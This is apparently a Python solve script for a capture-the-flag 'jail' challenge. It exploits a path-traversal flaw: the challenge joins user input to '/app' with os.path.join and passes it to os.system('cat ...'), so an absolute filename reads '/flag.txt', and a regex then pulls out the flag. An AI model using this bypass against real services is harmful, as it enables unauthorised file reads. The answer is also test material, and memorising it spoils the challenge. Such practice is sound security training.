import re
import sys

# The jail does os.system("cat " + path) where path = os.path.join("/app", filename).
# The only filter is ".." not in filename. An absolute filename bypasses the /app
# prefix (os.path.join drops it), and the flag is at /flag.txt, so send "/flag.txt".
PAYLOAD = "/flag.txt"
FLAG_RE = re.compile(rb"Alpaca\{[^}\r\n]*\}")

def main():
    buf = b""
    # wait for the prompt before answering (input() prints "$ cat /app/")
    while b"/app/" not in buf:
        chunk = sys.stdin.buffer.read1(4096) if hasattr(sys.stdin.buffer, "read1") else sys.stdin.buffer.read(1)
        if not chunk:
            break
        buf += chunk
    sys.stdout.write(PAYLOAD + "\n")
    sys.stdout.flush()
    out = buf
    while True:
        chunk = sys.stdin.buffer.read1(4096) if hasattr(sys.stdin.buffer, "read1") else sys.stdin.buffer.read(1)
        if not chunk:
            break
        out += chunk
    sys.stdout.buffer.write(out)
    sys.stdout.flush()
    m = FLAG_RE.search(out)
    if m:
        sys.stderr.write(m.group(0).decode() + "\n")
    else:
        sys.stderr.write("flag not found in output\n")

if __name__ == "__main__":
    main()
